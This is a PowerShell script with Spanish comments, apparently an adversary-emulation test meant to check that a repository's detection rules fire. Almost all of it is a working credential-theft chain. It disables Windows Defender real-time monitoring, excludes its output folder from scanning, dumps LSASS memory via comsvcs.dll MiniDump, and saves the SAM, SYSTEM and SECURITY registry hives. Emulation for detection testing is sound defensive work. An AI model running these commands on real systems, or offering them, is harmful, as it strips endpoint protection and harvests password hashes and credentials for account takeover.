# ============================================================================
#  USO AUTORIZADO Y EDUCATIVO ÚNICAMENTE
#  Ejecútalo SÓLO en una máquina de laboratorio tuya, aislada, de la que seas
#  responsable. Reproduce técnicas públicas de acceso a credenciales para VALIDAR
#  que las reglas de este repo (110030/110031/110032) saltan y que la respuesta
#  activa destruye el volcado. No lo lances contra sistemas de producción ni de
#  terceros.
# ============================================================================
#
# Cadena de acceso a credenciales en Windows, toda con binarios nativos
# (living off the land): no descarga Mimikatz, usa comsvcs.dll y reg.exe.
# MITRE: T1562.001 (deshabilitar Defender), T1003.001 (volcado LSASS), T1003.002 (volcado SAM).
$ErrorActionPreference = "Continue"
# Carpeta de "botín": por defecto temporal; cámbiala si tu lab usa otra ruta.
$out = if ($env:LOOT_DIR) { $env:LOOT_DIR } else { Join-Path $env:TEMP "cred-access-loot" }
New-Item -ItemType Directory -Force $out | Out-Null

Write-Output "== T1562.001: desactivar la protección en tiempo real de Defender"
Set-MpPreference -DisableRealtimeMonitoring $true
Add-MpPreference -ExclusionPath $out

Write-Output "== T1003.001: volcado de LSASS con comsvcs.dll MiniDump"
$lsass = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsass $out\lsass.dmp full

Write-Output "== T1003.002: volcado del registro SAM/SYSTEM/SECURITY"
reg save HKLM\SAM $out\sam.hive /y
reg save HKLM\SYSTEM $out\system.hive /y
reg save HKLM\SECURITY $out\security.hive /y

Write-Output "== resultado:"
Get-ChildItem $out | Select-Object Name, Length | Format-Table -AutoSize | Out-String
Write-Output "FIN-CRED-ACCESS"
